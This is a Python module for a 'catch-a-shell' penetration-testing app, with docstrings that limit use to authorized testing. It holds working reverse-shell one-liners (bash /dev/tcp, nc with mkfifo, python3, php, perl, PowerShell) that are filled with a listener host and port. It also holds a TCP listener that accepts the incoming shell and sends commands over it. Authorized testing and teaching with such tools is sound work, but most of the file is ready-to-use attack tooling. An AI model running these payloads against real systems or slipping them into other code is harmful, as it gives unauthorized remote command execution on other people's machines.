#!/usr/bin/env python3
"""shell: UI-free logic for the catch-a-shell app.

For authorized testing on your own or permitted systems. The app builds a
standard reverse-shell command for you to run on a test machine, listens on a
port for that machine to connect back, and lets you send commands over the
connection and read the output.

  local_ip()        this device's address on the network (the default LHOST)
  payloads()        the reverse-shell one-liners, filled with LHOST/LPORT
  Listener          binds a local port, accepts one connection, send()/lines()

The payloads are the well-known ones from any penetration-testing reference
(bash, nc, python, php, perl, PowerShell), with the listener address filled in.
The listener binds a port on this device only; it initiates nothing. Headless
with no CP0_REAL (a computer, cp0-preview, the selftest) uses a scripted sample
session and never binds a socket. Only use this on systems you own or are
authorized to test.
"""
import os
import socket
import threading
import time

try:
    import cp0
    HEADLESS = bool(cp0.HEADLESS)
except Exception:
    HEADLESS = os.environ.get("CP0_HEADLESS") == "1"


def _fake():
    if os.environ.get("CP0_FAKE") == "1":
        return True
    if HEADLESS and os.environ.get("CP0_REAL") != "1":
        return True
    return False


FAKE = _fake()
ETHICS = "Only use this on systems you own or are explicitly authorized to test."
DEFAULT_PORT = 4444


def local_ip():
    """This device's primary IP, used as the default callback address. In sample
    mode a stand-in. Setting up the UDP socket sets a route; it sends nothing."""
    if FAKE:
        return "10.0.0.2"
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(("192.0.2.1", 9))        # TEST-NET-1, no traffic leaves
            return s.getsockname()[0]
        finally:
            s.close()
    except OSError:
        return "0.0.0.0"


# Reverse-shell one-liners. {lhost}/{lport} are filled in. Standard references.
_TEMPLATES = [
    ("bash", "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
    ("bash -c", "bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"),
    ("nc mkfifo",
     "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {lhost} {lport} >/tmp/f"),
    ("python3",
     "python3 -c 'import socket,os,pty;s=socket.socket();"
     "s.connect((\"{lhost}\",{lport}));"
     "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/bash\")'"),
    ("php",
     "php -r '$s=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
    ("perl",
     "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,"
     "getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){"
     "open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}'"),
    ("powershell",
     "powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',"
     "{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,"
     "$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
     "$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text."
     "Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}\""),
]


def payloads(lhost, lport):
    """The reverse-shell commands with the listener address filled in. A plain
    token replace, not str.format, since some payloads contain literal braces."""
    out = []
    for name, tmpl in _TEMPLATES:
        cmd = tmpl.replace("{lhost}", str(lhost)).replace("{lport}", str(lport))
        out.append((name, cmd))
    return out


# ---------------------------------------------------------------- listener
class Listener:
    """Binds a local port and accepts one connection, then relays commands. In
    sample mode it replays a scripted session and binds nothing."""

    def __init__(self, port=DEFAULT_PORT):
        self.port = int(port)
        self.peer = None
        self.connected = False
        self.closed = False
        self._log = []
        self._sock = None
        self._conn = None
        self._lock = threading.Lock()
        self._fake_step = 0

    # -- lifecycle
    def start(self):
        if FAKE:
            self.peer = "10.0.0.7:51514"
            self.connected = True
            self._log.append("* sample shell connected from %s" % self.peer)
            self._log.append("id")
            self._log.append("uid=1000(test) gid=1000(test) groups=1000(test)")
            return
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind(("0.0.0.0", self.port))
        self._sock.listen(1)
        threading.Thread(target=self._accept, daemon=True).start()

    def _accept(self):
        try:
            conn, addr = self._sock.accept()
        except OSError:
            return
        conn.settimeout(0.3)
        with self._lock:
            self._conn = conn
            self.peer = "%s:%d" % addr
            self.connected = True
            self._log.append("* shell connected from %s" % self.peer)

    # -- interaction
    def send(self, cmd):
        """Send one command line and collect whatever comes back shortly after."""
        if FAKE:
            self._log.append("$ " + cmd)
            self._log.append(_fake_reply(cmd))
            return
        with self._lock:
            conn = self._conn
        if conn is None:
            return
        try:
            conn.sendall((cmd + "\n").encode())
            self._log.append("$ " + cmd)
        except OSError as e:
            self._log.append("! send failed: %s" % e)
            return
        time.sleep(0.4)
        self._drain()

    def _drain(self):
        with self._lock:
            conn = self._conn
        if conn is None:
            return
        chunks = []
        end = time.time() + 1.5
        while time.time() < end:
            try:
                data = conn.recv(4096)
            except socket.timeout:
                if chunks:
                    break
                continue
            except OSError:
                break
            if not data:
                break
            chunks.append(data)
        if chunks:
            text = b"".join(chunks).decode("utf-8", "replace")
            for line in text.splitlines():
                self._log.append(line)

    def poll(self):
        """Pick up a greeting/banner the shell sent on its own."""
        if not FAKE and self.connected:
            self._drain()

    def lines(self):
        return list(self._log)

    def stop(self):
        self.closed = True
        for s in (self._conn, self._sock):
            try:
                if s:
                    s.close()
            except OSError:
                pass
        self._conn = self._sock = None


_FAKE_REPLIES = {
    "id": "uid=1000(test) gid=1000(test) groups=1000(test)",
    "whoami": "test",
    "hostname": "target-vm",
    "pwd": "/home/test",
    "uname -a": "Linux target-vm 6.1.0 #1 SMP x86_64 GNU/Linux",
    "ls": "Desktop  Documents  notes.txt  project",
}


def _fake_reply(cmd):
    return _FAKE_REPLIES.get(cmd.strip(), "sh: %s: command ran (sample)" % cmd.split(" ")[0])


def mode():
    return "sample" if FAKE else "real"
